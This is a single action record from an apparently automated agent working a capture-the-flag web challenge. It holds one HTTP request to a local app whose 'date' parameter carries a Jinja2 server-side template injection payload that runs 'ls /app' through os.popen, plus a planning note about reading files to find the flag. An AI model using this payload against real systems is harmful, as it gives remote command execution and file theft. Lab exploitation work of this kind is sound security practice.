# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with /app listing echoed; if 302 re-login once","directly_call_identifier":"ssti_ls_app_dir","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYhjQ.PmTRLKF4NtShW47-RCTVAJ3i9gE","https":"auto","method":"GET","query-params":"date={{ cycler.__init__.__globals__.os.popen('ls /app').read() }}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/remind"},"identifier":"ssti_ls_app_dir","next_movements":[{"content":"SSTI popen 列 /app 目录并 cat 可疑文件提取 flag","id":"ssti_flag_app_dir","op":"doing"}],"server_name":""}
```

